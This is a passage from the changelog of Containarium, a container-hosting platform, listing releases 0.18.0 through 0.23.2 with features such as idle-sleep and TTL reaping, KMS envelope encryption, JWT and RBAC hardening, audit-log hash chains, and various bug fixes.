  kept, wakes on access) — no separate `toggle_auto_sleep` call to forget. The
  stop half of the default-sleep→default-dead model (birth TTL is the delete
  half). Off by default. (#524)
- **Two-phase reaping — `containarium create --delete-after-stopped <dur>`** —
  completes the lifecycle's second timer: a box left STOPPED past this window is
  auto-deleted (disk reclaim) after idle-stop already reclaimed CPU/RAM. The
  clock runs from the stop transition and RESETS when the box is woken, so a box
  you keep investigating is never reaped — only one left continuously stopped
  is. A **separate opt-in** from idle-stop/auto-sleep: a scale-to-zero box that
  merely sleeps is never deleted just for being stopped. `ttlsweeper.Decide` now
  deletes on either the absolute TTL or the stopped→delete window; the daemon
  stamps `stopped_at` on stop and clears it on start. Off by default. (#525)

### Fixed

- **Auto-sleep no longer stops a box with an active session.** The idle signal
  treated a long-lived open connection (e.g. an SSH/exec debug session) as
  last-active at its *start*, so a session open longer than the idle threshold
  looked idle and the box was slept mid-debug. An open connection now counts as
  active-as-of-now; the box stays awake while anyone is connected and becomes
  sleep-eligible only after the session closes. (#524)

## [0.23.2] - 2026-06-06

### Added

- **`ProxyRoute.container_name`** — `GetRoutes` now returns the container behind each route in a dedicated field instead of overloading `app_name` (the display name), so a multi-tenant control plane can key its route reconciler on the box identity. Additive; `app_name` unchanged. (#511)

### Fixed

- **Sentinel periodic recovery retry** — a backend that goes down is retried with backoff instead of being given up on after the first failed recovery attempt. (#515)
- **Spot VMs are private-by-default in sentinel mode** — `spot_vm_external_ip=false` so a spot backend no longer gets a public IP it doesn't need; the sentinel fronts it. (#518)

## [0.23.1] - 2026-06-06

### Fixed

- **GCP KMS backend re-reads its token file** — the access token is reloaded per request, so a sidecar-refreshed `CONTAINARIUM_GCP_KMS_TOKEN_FILE` is picked up without a daemon restart. (#509)

## [0.23.0] - 2026-06-06

Minor release: pluggable KMS envelope encryption (with an AWS backend and an admin API), shared CephFS volumes, off-host database backups, node-VM scaffolding, and release-drift visibility. Packages all `main` work since v0.22.10.

### Added

- **KMS envelope encryption for tenant secrets** — pluggable backends (`inproc` / `vault` / `gcp` / `aws`, via `CONTAINARIUM_KMS_BACKEND`) wrap a per-row Data Encryption Key under a KMS-resident Key Encryption Key; legacy rows migrate in place. Includes the **AWS KMS** backend (hand-rolled SigV4, no vendor SDK) and a **`KmsService`** admin API — `GetKMSStatus` / `GetEnvelopeCoverage` / `MigrateToEnvelope` — plus a `containarium kms` CLI and admin-scoped MCP tools. (#490, #504)
- **Shared multi-writer CephFS volumes** — proto-first `VolumeService` (create / list / delete / attach / detach), capability-gated on a `cephfs` storage pool (single-node ZFS hosts get a clear error). (#500)
- **Off-host database backups** — `containarium backup` runs `pg_dump` inside a tenant's container and stores the compressed dump on the host or in a GCS bucket (`BackupService` + CLI + MCP); restores verify the dump's SHA-256 first. (#495)
- **`containarium node`** — carve a host into GPU/CPU node-VMs (design + scaffold). (#502)
- **Compose secret/OTel delivery via `env_file`** — nested docker/compose apps don't inherit the LXC environment, so the daemon drops a dotenv file at a fixed path they reference via `env_file:`; the OTel-only env-file mechanism was generalized into a shared delivery seam. (#493, #494)
- **Release-drift visibility** — `GetLatestRelease` endpoints + a CLI update check + a webui Versions panel with per-backend "Upgrade now". (#498, #505)
- **In-container KMS broker design note** — `docs/security/KMS-BROKER-DESIGN.md`: brokering envelope encrypt/decrypt to tenant workloads without handing them the KEK. (#499)
- **System-wide GitHub-runner cap + reconcile controller.** (#489)

### Fixed

- **`ssh_host` is the source of truth for SSH** — the daemon's per-container `ssh_host` is authoritative; the MCP/CLI build the connect target (`user@ssh_host`) from it rather than reconstructing a host. (#503)
- **Login auto-disambiguates a colliding default device name** to avoid a stranded session. (#496)
- **`list_backends` decodes proto-JSON string-encoded int64.** (#501)

## [0.22.10] - 2026-06-04

Patch-release window (0.22.5 → 0.22.10): GitHub-runner provisioning hardening, jump-server multi-key sync, token-to-shell `connect`, and cloud route/actuation plumbing — plus the features that were pending after 0.22.0.

### Added

- **`containarium connect <box>`** — token-to-shell access with no SSH-key setup (+ MCP tool + Tier-2 sessions). (#466, #467)
- **Cloud-assigned container routes exposed at the host edge**, with disk + GPU wired into the cloud actuator's create path. (#463, #465, #469)
- **`RUNNER_DNS`** to pin the GitHub-runner box resolver. (#480)
- **GPU passthrough validation** — `ValidateGPU` RPC + `containarium backends validate-gpu` CLI + `backend_validate_gpu` MCP tool launch a throwaway `nvidia.runtime` LXC, run `nvidia-smi`, and report usable/model/driver (forwarding to the owning peer for remote backends); plus a standalone `scripts/validate-gpu-passthrough.sh` host→VM migration gate. Hardware-verified on an RTX 3090. (#316, #413, #415)
- **`containarium create --no-ssh-key`** — keyless, platform-managed service tenants: no `authorized_keys` seeded, operated via `incus exec` / the daemon. (#388)
- **`containarium backends versions`** — cluster version overview: each backend's daemon version vs the latest release, with a per-backend current/behind status. (#354)
- **Python telemetry distro exports traces + OTLP gRPC** — installs a real `TracerProvider`/`BatchSpanProcessor` (was a no-op that dropped spans) and selects the gRPC vs HTTP exporter from `OTEL_EXPORTER_OTLP_PROTOCOL`, via a new `grpc` extra. (#386)
- **Managed `*.<base-domain>` wildcard TLS** — with DNS-01 configured, the daemon auto-provisions (and self-heals) the wildcard subject at edge startup. (#389)
- **Podman tenant reboot durability** — `--podman` create enables the system + per-user `podman-restart.service` and `loginctl enable-linger`, so restart-policy workloads return after a host reboot/preemption; with a reboot-survival e2e. (#387, #497)
- **Deploy guard for the sentinel HMAC secret** — `scripts/deploy-binary.sh` refuses to swap a v0.19.0+ binary onto a host missing a ≥32-byte `CONTAINARIUM_SENTINEL_AUTH_SECRET`, with a new `docs/SENTINEL-AUTH-SECRET.md` runbook. (#341)

### Fixed

- **Runner provisioning SSHes as the daemon-assigned username**, not the requested name — previously left boxes orphaned and undeletable-by-name on the multi-tenant cloud. (#483)
- **Jump-server authorizes ALL request `ssh_keys`**, not just the first, and syncs create-request keys to `authorized_keys`. (#470, #471, #473)
- **Runner install** grants the runner user sudo + clears stale ephemeral config, and retries the install-state SSH probe across the keysync window. (#476, #478)
- **Fractional CPU requests** — `resources.cpu` in millicpu/decimal (`250m`, `0.25`) now maps to `limits.cpu.allowance`; whole cores still use `limits.cpu`. (#401)
- **sshpiper no longer drops live SSH sessions** on container create/delete — the yaml plugin re-reads its config per connection. (#301)
- **Caddy edge self-heals after a stub-Caddyfile revert** — the route sync rebuilds the base config, and stale `:80/:443` DNAT to a recreated Caddy container IP is reconciled away. (#400)
- **Terraform `containarium_version` upgrades take effect** — startup scripts reconcile the installed binary to the requested version on every boot. (#385)
- **eBPF Phase 0 `validate.sh` builds on stock Ubuntu** — added the multiarch include path so `clang -target bpf` finds `<asm/types.h>`. (#315)
- **Edge layer4 no longer deactivates on an empty route set**, fixing a create-flap. (#416)
- **`--http` CLI hardened against HTTP/2 edge resets** — pins HTTP/1.1, the ALPN to `http/1.1`, and drains response bodies. (#422, #468)
- **Incus exec retries the transient "Failed to retrieve PID" error.** (#425)

## [0.22.0] - 2026-05-31

Minor release: managed DNS-01 wildcard TLS, multi-domain Caddy apex management, fleet version visibility, and multi-key collaborators.

### Added

- **DNS-01 ACME for wildcard certs** — the core Caddy build now bundles the `caddy-dns` module, so the daemon issues/renews wildcard certificates via DNS-01 instead of per-host HTTP-01, with a single source of truth for the DNS-provider→module map. (#378)
- **Daemon Caddy-manages the apex of every `PublicBaseDomain`** — multi-base-domain support: each configured apex is served and auto-TLS'd. (#213)
- **Per-backend daemon version** in `get_system_info` and `/v1/backends`, so fleet version drift is visible without SSHing each host. (#354, Phase A0)
- **`GetLatestRelease` "update available" check** — the daemon can report whether a newer release exists. (#354, Phase A1)
- **`AddCollaborator` accepts multiple SSH keys** in a single call. (#369)
- **Sentinel HMAC-misconfig surfaced in `/status`** — a machine-readable `sentinel_auth_misconfigured` flag so monitoring can alert directly on the missing/short `CONTAINARIUM_SENTINEL_AUTH_SECRET` 401 loop. (#341, #373)
- **sshpiper-reload repro harness** (`hacks/repro/`) for validating hot-reload behavior (#301), with a single-VM Multipass bring-up. (#374)

### Fixed

- **App-side OpenTelemetry monitoring unblocked end-to-end** — the `--monitoring=true` ingest path now reaches the central collector. (#370, #371)

### Changed

- **Terraform module**: 0.9.x→0.21.x migration note plus a `sentinel_auth_secret` guard, so upgrades don't silently hit the HMAC 401 loop. (#375)

## [0.21.0] - 2026-05-29

Minor release: `--git-source` create plus a wake-on-HTTP fix.

### Added

- **`containarium create --git-source`** — the daemon fetches a git repo into the box at create time. (#363)

### Fixed

- **Wake-on-HTTP** returns 404 instead of a futile container start for routes with no backing container. (#362)

## [0.20.0] - 2026-05-29

Minor release: app-side OpenTelemetry distros for Python and Go, plus a wake-on-HTTP fix.

### Added

- **App-side OpenTelemetry distros for Python and Go** — `containarium-telemetry` (PyPI) and `github.com/footprintai/containarium/distros/go/containariumotel` ship as opinionated wrappers over the vanilla OTel SDKs. One-line init (`containarium_telemetry.init()` / `containariumotel.Init(ctx)`) wires the MeterProvider with the platform's resource attributes (`container.id`, `backend.id`, `service.namespace`, `service.version`) plus a defended `containarium.distro` support stamp, against the central collector that ships with `--monitoring=true`. See `docs/TELEMETRY-DISTRO-DESIGN.md`.

- **`containarium-instrument` console script** (Python) — always installed with the base package. Wraps `opentelemetry-instrument` so auto-instrumentation picks up the distro's defaults without app code changes. Adds `--dry-run` to print the resolved config (endpoint, redacted bearer headers, distro stamp) for first-line "why no metrics" debugging.

- **`containariumotel.HTTPMiddleware` + `containariumotel/grpc` sub-package** (Go) — thin wrappers over the canonical `otelhttp` / `otelgrpc` packages. gRPC ships as a sub-package so the gRPC transitive dependency only lands in apps that opt in.

- **`examples/helloworld-go`** — symmetric with the Python helloworld. Tiny HTTP server demonstrating Init + HTTPMiddleware + a hand-rolled `helloworld.requests` counter, plus a deploy.sh / systemd unit ready for the standard agent-native push flow.

- **CI workflows for the Python distro**: `distros-py-ci.yml` runs the test matrix (3.9, 3.10, 3.11, 3.12) on PRs touching `distros/py/**`; `distros-py-release.yml` publishes to PyPI via Trusted Publishing on every `v*` tag.

### Changed

- **`examples/helloworld-python` now uses `containarium-telemetry`** — two-line distro init in `app.py` plus a `helloworld.requests` counter, `requirements.txt` for the PyPI dep, and a `pip install --user` step added to `deploy.sh`. systemd unit unchanged.

- **`internal/metrics/otel.go` dogfoods the Go distro** — replaced the daemon's ad-hoc `otlpmetrichttp.New` / `resource.New` setup with `containariumotel.Init(ctx, WithServiceName, WithEndpoint, WithMetricInterval)`. `WithEndpoint` is the new distro option that wraps `otlpmetrichttp.WithEndpointURL` so callers that need a non-default ingest path (VictoriaMetrics' `/opentelemetry/api/v1/push`) don't have to fall back to env-only configuration.

### Fixed

- **wake-on-HTTP rejected every wake with "no authenticated subject in request context"** ([#357](https://github.com/FootprintAI/Containarium/pull/357)). The wake proxy invoked the container-start path with a bare `context.Background()`, so `StartContainer`'s authz gate (`RequireScope` + `AuthorizeTenant`) rejected the call — an inbound request routed to a scaled-down container returned `503 wake: start: ...` instead of waking it, making wake-on-HTTP (scale-down Phase 3) inert. Wake is a daemon-internal action triggered by a possibly-unauthenticated inbound request, so the proxy now stamps the `_system` identity (admin role, unrestricted scope) on the wake context — the same pattern the autosleep ticker and peer forwarders already use. Adds a regression test asserting the starter receives a system-identity context.

## [0.19.3] - 2026-05-27

Patch release fixing CI box creation on non-GCP backends.

### Fixed

- **jump-server: gate google-guest-agent / pwd-lock dance on GCP-only hosts** ([#351](https://github.com/FootprintAI/Containarium/issues/351) / [#352](https://github.com/FootprintAI/Containarium/pull/352)). The useradd precondition sequence — `systemctl stop google-guest-agent`, wait for `/etc/.pwd.lock` to clear, force-remove if stuck — was hardcoded for GCP VMs (where `google-guest-agent` races with local `useradd` via OS Login). On any non-GCP backend (VirtualBox lab spot, on-prem, AWS, Azure, …) the service doesn't exist; running the dance produced misleading "Access denied" stderr and force-removed lockfiles held legitimately by other processes, blocking every `containarium create` that landed on that backend.

  Fix: new `isGCPHost()` (backed by `systemd-detect-virt`, cached behind `sync.Once`) gates both `retryUseraddWithLockWait` and `waitForLocksAndRun`. Non-GCP hosts skip straight to the generic `flock + useradd` retry loop; GCP-VM deploys are byte-equivalent to v0.19.2. v0.19.2's "lacks privilege" final-error stops being misleading on non-GCP hosts — if useradd still fails after this, it's a real permission problem.

## [0.19.2] - 2026-05-27

Patch release covering the sentinel-side incident-response footguns shaken out during today's investigation: a silent tunnel-server enablement bug, three loopback / authorized-keys observability gaps that turned routine reconnects into hours-long operator drilling sessions, and the sentinel↔daemon HMAC misconfig that 401s every keysync without warning.

### Fixed

- **sentinel tunnel-server silently disabled when only `--tunnel-token-policy` is set** ([#337](https://github.com/FootprintAI/Containarium/issues/337) / [#344](https://github.com/FootprintAI/Containarium/pull/344)). Two gate conditions in `cmd/sentinel.go` checked `--tunnel-token != ""` but ignored `--tunnel-token-policy`; operators following the per-pool policy syntax got no listener and no error. Gates now accept either flag.

- **loopback aliases leaked on sentinel shutdown** ([#337](https://github.com/FootprintAI/Containarium/issues/337) follow-up / [#346](https://github.com/FootprintAI/Containarium/pull/346)). The per-spot `127.0.0.x` aliases persisted across restarts, blocking fresh allocations from the 127.0.0.2-254 pool. New `TunnelRegistry.UnregisterAll()` is `defer`-wired at both registry-creation sites; clean shutdown AND `SIGINT`/`SIGTERM` both drop every alias before exit.

- **HMAC sentinel-auth misconfig was silent** ([#341](https://github.com/FootprintAI/Containarium/issues/341) §1 / [#347](https://github.com/FootprintAI/Containarium/pull/347)). When `CONTAINARIUM_SENTINEL_AUTH_SECRET` was missing the daemon 401'd every protected request and the sentinel emitted unsigned requests forever — with only a single startup `WARNING` line that scrolled out of journals within hours. Both sides now log a rate-limited `WARNING` (once per 60s) on every actual cycle, so operators tailing the journal during an incident see the misconfig in real time.

- **stale `/authorized-keys` entries for deleted tenants** ([#343](https://github.com/FootprintAI/Containarium/issues/343) / [#348](https://github.com/FootprintAI/Containarium/pull/348)). When a tenant container was deleted but the host user / home dir survived (userdel lock contention, manual provisioning), sshpiper would accept the client's key and then the relay would fail mid-session with `Container <name>-container not found`. The keys endpoint now filters at read time using a `containerExistsFn` callback wired to the live container registry, and logs orphan entries with the exact cleanup command. Bonus: system accounts (`ubuntu`, `root`, anything in `/home` without a matching tenant) are also dropped from the response — they were always returned and were never valid sshpiper upstreams.

- **loopback alias allocator drifted upward across reconnects** ([#342](https://github.com/FootprintAI/Containarium/issues/342) / [#349](https://github.com/FootprintAI/Containarium/pull/349)). The previous `nextIP` cursor advanced monotonically and never rewound on `Unregister`, so a single backend that bounced landed on a different `127.0.0.X` each time. `allocateOctet(spotID)` now derives a deterministic preferred slot from `fnv32a(spotID) mod 253 + 2` and linear-probes only on collision. A backend that reconnects gets the same slot — sshpiper config stays valid through churn and `ss -tlnp` output matches the config.

### Known issues

- Sentinel `[keysync]`/`[certsync]` 401s against pre-tightening spots from the v0.18+ endpoint-auth change ([#345](https://github.com/FootprintAI/Containarium/issues/345)). Needs a design call on the sentinel↔spot trust model (PSK vs JWT vs mTLS); deferred.
- #341 §2 (deploy script auto-provisions the env var on upgrade) is a deploy-automation concern and tracked on the issue.

## [0.19.1] - 2026-05-27

Patch release fixing the embedded Grafana monitoring iframe on auth-enabled deploys.

### Fixed

- **monitoring iframe 401** ([#338](https://github.com/FootprintAI/Containarium/issues/338) / [#339](https://github.com/FootprintAI/Containarium/pull/339)). The webui's monitoring page iframes `/grafana/d/...` on the same origin, but browsers can't attach `Authorization: Bearer …` headers to `<iframe src=…>` loads — so every embedded Grafana request hit the daemon's auth middleware bare and got `{"error":"missing authorization header","code":401}`. The page was functionally broken on any deploy with auth enabled.

  Fix: the daemon's `auth.AuthMiddleware.HTTPMiddleware` now accepts a `containarium_session` cookie as a fallback to the bearer header (bearer still wins when both are present). New `POST/DELETE /v1/auth/session` endpoint promotes/clears the cookie (HttpOnly, SameSite=Lax, Secure unconditionally, Max-Age bounded by JWT lifetime). The webui calls the promote endpoint on monitoring-page mount before painting the iframe. Cookie value is the raw JWT — no new credential material, no change to revocation / expiry / refresh-token rejection semantics. CLI/MCP/API clients see no behavior change.

### Known issues

- The sentinel's `tunnel-server` silently fails to accept tunnel-client connections when `--tunnel-token` is omitted in favor of policy-only flags ([#337](https://github.com/FootprintAI/Containarium/issues/337)). Workaround documented on the issue; fix deferred to a follow-up release.

## [0.19.0] - 2026-05-27

Headline: **agent-box reaches the CI surface** — the platform now provisions GitHub-Actions ephemeral runners, owns the compose-autostart contract end-to-end, and ships the MCP / CLI surface (`login`, `whoami`, `ssh setup`, `runner provision`, compose-autostart tools) that lets an agent or a script drive a Containarium host without hand-rolling SSH glue. Plus the trailing useradd-on-jumpserver fixes that closed [`cloud#163`](https://github.com/FootprintAI/Containarium-cloud/issues/163).

### Added — CI runner pool

- **Runner kit** ([#302](https://github.com/FootprintAI/Containarium/pull/302), [#304](https://github.com/FootprintAI/Containarium/pull/304)) — Containarium as a GHA ephemeral runner pool; `containarium runner provision` CLI + MCP tool spins one up agent-driven.
- **Pattern B docs** ([#303](https://github.com/FootprintAI/Containarium/pull/303)) — runner orchestrates nested per-job, with the trade-offs vs. flat pools written down.

### Added — compose-autostart end-to-end

- **Phase B** — agent-box MCP tools ([#310](https://github.com/FootprintAI/Containarium/pull/310))
- **Phase C** — daemon proto + RPC + CLI ([#317](https://github.com/FootprintAI/Containarium/pull/317), [#323](https://github.com/FootprintAI/Containarium/pull/323), [#324](https://github.com/FootprintAI/Containarium/pull/324))
- **Phase D** — `containarium create --auto-restart-compose=<dir>` ([#326](https://github.com/FootprintAI/Containarium/pull/326))
- **Platform compose-autostart MCP tools** ([#325](https://github.com/FootprintAI/Containarium/pull/325))
- **Design note** ([#309](https://github.com/FootprintAI/Containarium/pull/309)) — captures why this lands platform-level rather than per-image.

### Added — CLI / MCP surface

- **`containarium login` / `logout` / `whoami`** ([#305](https://github.com/FootprintAI/Containarium/pull/305)) — A3 of the agent-onboarding plan; replaces ad-hoc `~/.containarium/credentials.json` editing.
- **`containarium ssh setup` / `list` / `remove` / `propagate`** + **`login --with-ssh-setup`** ([#307](https://github.com/FootprintAI/Containarium/pull/307)) — A5/A6/A7; one-shot SSH key onboarding from any client.
- **MCP credentials.json fallback for token** ([#311](https://github.com/FootprintAI/Containarium/pull/311)) — A4; MCP tools pick up the credentials file when no env token is set.
- **TTL CLI verbs** — `containarium ttl set / get / unset` ([#297](https://github.com/FootprintAI/Containarium/pull/297)) for box auto-delete scheduling.
- **TTL sweeper + handler** ([#299](https://github.com/FootprintAI/Containarium/pull/299), [#300](https://github.com/FootprintAI/Containarium/pull/300)) — proto RPC + decision logic + keep-on-failure chain.
- **Agent-box CI MCP resources** ([#298](https://github.com/FootprintAI/Containarium/pull/298), [#296](https://github.com/FootprintAI/Containarium/pull/296)) — `ci-context` + `ci-prompt` resources with an opinionated debug playbook.
- **Post-login banner rotation hint** ([#333](https://github.com/FootprintAI/Containarium/pull/333)) — K2; banner now nudges users toward token rotation.
- **Env-var defaults + CLI-only install script** ([#295](https://github.com/FootprintAI/Containarium/pull/295)) — unblocks the GHA Action path.

### Added — Air-gapped install + ebpf

- **Air-gapped install bundle** ([#308](https://github.com/FootprintAI/Containarium/pull/308), E3b) — `offline-install.sh`, release-pipeline matrix, GHES support.
- **ebpf Phase 0** ([#292](https://github.com/FootprintAI/Containarium/pull/292)) — bridge-attach validator (shell + Go paths).

### Fixed — Jump-server useradd reliability

The fail-fast + serialization fixes that took the useradd path from "retries-until-misleading-lock-error" to "errors clearly, immediately":

- **Surface useradd output when all retries exhaust** ([#320](https://github.com/FootprintAI/Containarium/pull/320)) — `lastOutput` captured so the final error includes the real stderr.
- **Fail-fast on `Permission denied`** ([#322](https://github.com/FootprintAI/Containarium/pull/322), closes [containarium-run#15](https://github.com/FootprintAI/containarium-run/issues/15)) — distinguishes "non-root can't write /etc/passwd" from "transient lock," fails immediately on the former.
- **Serialize useradd + exponential backoff + mid-loop lock cleanup** ([#335](https://github.com/FootprintAI/Containarium/pull/335), closes [cloud#163](https://github.com/FootprintAI/Containarium-cloud/issues/163)) — concurrent useradds no longer thrash; stale locks get cleaned up between attempts.

### Fixed — Other

- **`containarium version` subcommand on install** ([#321](https://github.com/FootprintAI/Containarium/pull/321)) — installer now uses the actual subcommand rather than `--version` which isn't a flag.

### Tests / Docs

- **MCP K3 + K4 + K5 + 60-second doc** ([#334](https://github.com/FootprintAI/Containarium/pull/334)) — API-token verify tests + new operator quickstart.
- **VM-migration plan + OSS-disclosure rule** ([#313](https://github.com/FootprintAI/Containarium/pull/313)) — host→VM migration plan written down; CLAUDE.md gains a rule on what may leak into OSS commits.

### Chores

- **Scrub leaked deploy tokens + apply OSS-anonymization rule** ([#314](https://github.com/FootprintAI/Containarium/pull/314)) — closes a token leak from an earlier commit; the rule from #313 in force from here on.
- **Dependencies**: bumps for `google.golang.org/api`, `grpc-gateway/v2`, `mcp-go`, `pgx/v5`, `cloud.google.com/go/compute`, and `docker/setup-buildx-action` ([#319](https://github.com/FootprintAI/Containarium/pull/319), [#327](https://github.com/FootprintAI/Containarium/pull/327), [#328](https://github.com/FootprintAI/Containarium/pull/328), [#329](https://github.com/FootprintAI/Containarium/pull/329), [#330](https://github.com/FootprintAI/Containarium/pull/330), [#332](https://github.com/FootprintAI/Containarium/pull/332)).

## [0.18.0] - 2026-05-22

Ships the **zero-trust security audit remediation** — 46 PRs across 5 phases closing all 41 numbered findings from the internal audit ([`docs/security/ZERO-TRUST-AUDIT.md`](docs/security/ZERO-TRUST-AUDIT.md)). The headline shifts: every API surface is now authenticated by scope, every secret is decryptable through a pluggable KMS, every audit log row is in a tamper-evident hash chain, and every container-image pull is verified against the registry's published digest. Operators get a full runbook at [`docs/security/OPERATOR-SECURITY-RUNBOOK.md`](docs/security/OPERATOR-SECURITY-RUNBOOK.md).

### Security — Authentication & RBAC

- **JWT hardening — `iss` / `aud` / minimum secret length** ([#231](https://github.com/FootprintAI/Containarium/pull/231)). Every issued token now carries `iss=containarium` + `aud=containarium-api`; ValidateToken refuses tokens missing either. Daemon refuses to start with a JWT secret shorter than 32 bytes.
- **Refresh-token rotation (`tt` claim)** ([#254](https://github.com/FootprintAI/Containarium/pull/254), [#255](https://github.com/FootprintAI/Containarium/pull/255)). Tokens now carry `tt=access|refresh`; only `access` authenticates the API surface. New `RefreshToken` RPC mints a fresh `(access, refresh)` pair and revokes the input refresh token's `jti` — refresh tokens are single-use. Replay returns Unauthenticated.
- **JWT revocation (`jti` + revocation list)** ([#248](https://github.com/FootprintAI/Containarium/pull/248), [#249](https://github.com/FootprintAI/Containarium/pull/249), [#252](https://github.com/FootprintAI/Containarium/pull/252), [#278](https://github.com/FootprintAI/Containarium/pull/278), [#279](https://github.com/FootprintAI/Containarium/pull/279)). Every token carries a `jti` claim; new Postgres-backed `RevocationStore` rejects revoked tokens at auth time. Operator surface: `containarium token {revoke,list-revoked,inspect}`, MCP `revoke_token` tool (`tokens:write` scope), `RevokeToken` / `ListRevokedTokens` RPCs.
- **Per-tool MCP scopes** ([#250](https://github.com/FootprintAI/Containarium/pull/250)). MCP tokens can be issued with narrow `--scopes` (e.g. `containers:read`, `secrets:write`); each tool checks its required scope, returning least-privilege-friendly errors instead of running.
- **Daemon-side scope enforcement on REST/gRPC** ([#251](https://github.com/FootprintAI/Containarium/pull/251), [#253](https://github.com/FootprintAI/Containarium/pull/253), [#265](https://github.com/FootprintAI/Containarium/pull/265), [#266](https://github.com/FootprintAI/Containarium/pull/266)). Scope claims now propagate end-to-end and gate every server-side handler — agent-side scope filtering can't be the only barrier.
- **Admin RBAC on cluster-level ops** ([#234](https://github.com/FootprintAI/Containarium/pull/234), [#246](https://github.com/FootprintAI/Containarium/pull/246), [#247](https://github.com/FootprintAI/Containarium/pull/247)). 33 cluster-wide RPCs now require the `admin` role; container-scoped RPCs additionally require ownership match (`container_name` → owner authz on 7 endpoints including traffic and ClamAV).
- **WebSocket subprotocol auth** ([#245](https://github.com/FootprintAI/Containarium/pull/245)). Terminal + SSE WebSockets now authenticate via Sec-WebSocket-Protocol bearer rather than `?token=` query parameters, which leak through proxies and access logs.
- **Endpoint-auth tightening** ([#233](https://github.com/FootprintAI/Containarium/pull/233)). All non-public endpoints now require valid JWT; previously-anonymous paths gated.

### Security — Secrets & KMS envelope encryption

- **KMS envelope encryption** (audit C-HIGH-6) — full 6-phase rollout that lets operators pull the decrypt key off the daemon host into a managed KMS.
  - **Phase A** — `KMSClient` interface + in-process no-op impl ([#268](https://github.com/FootprintAI/Containarium/pull/268))
  - **Phase B** — Store envelope-path wiring, dual-mode reads ([#269](https://github.com/FootprintAI/Containarium/pull/269))
  - **Phase D** — legacy→envelope migration tool + coverage CLI ([#270](https://github.com/FootprintAI/Containarium/pull/270))
  - **Phase E** — `CONTAINARIUM_REQUIRE_ENVELOPE=true` retirement gate ([#272](https://github.com/FootprintAI/Containarium/pull/272))
  - **Phase F** — Vault Transit backend (raw HTTP, no SDK dependency) ([#271](https://github.com/FootprintAI/Containarium/pull/271))
  - **Phase C** — Google Cloud KMS backend ([#281](https://github.com/FootprintAI/Containarium/pull/281))
- **tmpfs secret delivery** (audit C-MED-4) — new `--delivery=file` mode writes secrets to `/run/secrets/<NAME>` (tmpfs, mode `0440 root:<tenant>`) instead of env vars, which are visible in `/proc/<pid>/environ` to anyone who can shell into the container.
  - **Phase A** — field plumbing ([#274](https://github.com/FootprintAI/Containarium/pull/274))
  - **Phase B-1** — file writer ([#275](https://github.com/FootprintAI/Containarium/pull/275))
  - **Phase B-2** — chown to tenant user ([#276](https://github.com/FootprintAI/Containarium/pull/276))
  - **Phase B-3** — re-stamping reconciler (60s tick) ([#277](https://github.com/FootprintAI/Containarium/pull/277))
- **Postgres credentials from secret-file** ([#260](https://github.com/FootprintAI/Containarium/pull/260)). New `CONTAINARIUM_POSTGRES_URL_FILE` / `_PASSWORD_FILE` env vars let operators store DB credentials at `0600` files instead of inline env. Permissions checked at load.
- **Master-key file permission check** ([#235](https://github.com/FootprintAI/Containarium/pull/235)). Daemon refuses to start if `/etc/containarium/secrets.key` has any non-owner bit set — catches umask drift and ownership change.

### Security — Audit log & tamper evidence

- **Audit-log hash chain** ([#243](https://github.com/FootprintAI/Containarium/pull/243)). Every audit row now carries `prev_hash` + `row_hash` (Phase 4.5). `SELECT FOR UPDATE` on the chain tail serializes concurrent appends; a tampered row breaks the chain and is detected by `containarium audit verify`.
- **Audit hygiene** ([#242](https://github.com/FootprintAI/Containarium/pull/242)). Sensitive fields (tokens, passwords, key material) redacted at insert; request-correlation IDs propagated end-to-end; tightened file permissions on audit artifacts.
- **Operator-facing audit CLI** ([#280](https://github.com/FootprintAI/Containarium/pull/280)). `containarium audit query` filters by username/action/resource-type/time-range; `containarium audit verify` walks the hash chain in batches and reports the first broken row. Direct Postgres access; no daemon route needed.

### Security — Supply-chain (image digest verification)

- **Registry allowlist + operator-enforced digest pinning** ([#236](https://github.com/FootprintAI/Containarium/pull/236), [#261](https://github.com/FootprintAI/Containarium/pull/261)). `CONTAINARIUM_ALLOWED_IMAGE_REGISTRIES` restricts which simplestreams remotes are reachable; `CONTAINARIUM_REQUIRE_IMAGE_DIGEST` forces every image reference to end with `@sha256:<64-hex>` (sha256 only, lowercase-hex).
- **Full registry-side digest verification** (audit B-HIGH-1) — end-to-end pull-byte verification gated by a single env var.
  - **Design** — pre-pull simplestreams resolve + post-pull defense-in-depth ([#282](https://github.com/FootprintAI/Containarium/pull/282))
  - **Phase A** — simplestreams index resolver ([#283](https://github.com/FootprintAI/Containarium/pull/283))
  - **Phase B** — `CONTAINARIUM_VERIFY_IMAGE_DIGEST=true` pre-pull gate ([#284](https://github.com/FootprintAI/Containarium/pull/284))
  - **Phase D** — operator runbook + soak-mode rollout pattern ([#285](https://github.com/FootprintAI/Containarium/pull/285))
  - **Phase C** — post-pull `volatile.base_image` fingerprint check (defense-in-depth) ([#288](https://github.com/FootprintAI/Containarium/pull/288))
  - **Follow-ups** — VERIFY-without-REQUIRE startup WARNING + abuse tripwires ([#286](https://github.com/FootprintAI/Containarium/pull/286)); TTL cache for the simplestreams resolver ([#287](https://github.com/FootprintAI/Containarium/pull/287))

### Security — Sentinel, TLS, and operational hardening

- **`/wake/` source-IP allowlist** ([#244](https://github.com/FootprintAI/Containarium/pull/244)). Wake-on-HTTP rejects callers outside `CONTAINARIUM_WAKE_TRUSTED_PROXIES`; before, anyone on the daemon's network could trigger a wake by crafting `Host`.
- **MCP HTTPS pinning + OTel bind override** ([#238](https://github.com/FootprintAI/Containarium/pull/238)). MCP tools refuse non-HTTPS daemon URLs unless explicitly opted in; OTel receiver bind is operator-configurable rather than wildcard-default.
- **Fail-closed startup checks** ([#235](https://github.com/FootprintAI/Containarium/pull/235)). Daemon refuses to start when a JWT secret is configured but unreadable, or when `REQUIRE_ENVELOPE=true` but no KMS backend is wired.
- **Terraform firewall tightening** ([#237](https://github.com/FootprintAI/Containarium/pull/237)). Sentinel SSH port narrowed from `22` (open to `0.0.0.0/0`) to operator-supplied allowlist; defaults removed. IAP-only mode for management access.
- **OTel collector-side bearer enforcement** ([#263](https://github.com/FootprintAI/Containarium/pull/263), [#264](https://github.com/FootprintAI/Containarium/pull/264), audit C-HIGH-5 closed). Collector now rejects un-bearered OTLP submissions when `OTEL_BEARER_REQUIRED=true`; daemon stamps the bearer header on monitoring-enabled containers.
- **Input bounds + explicit SSH-key newline check** ([#240](https://github.com/FootprintAI/Containarium/pull/240)). `CreateContainer` rejects oversized `ssh_keys` / `stack_parameters` / `labels`; SSH-key validator rejects embedded `\r\n` before base64-decode (previously rejection was incidental, not load-bearing).
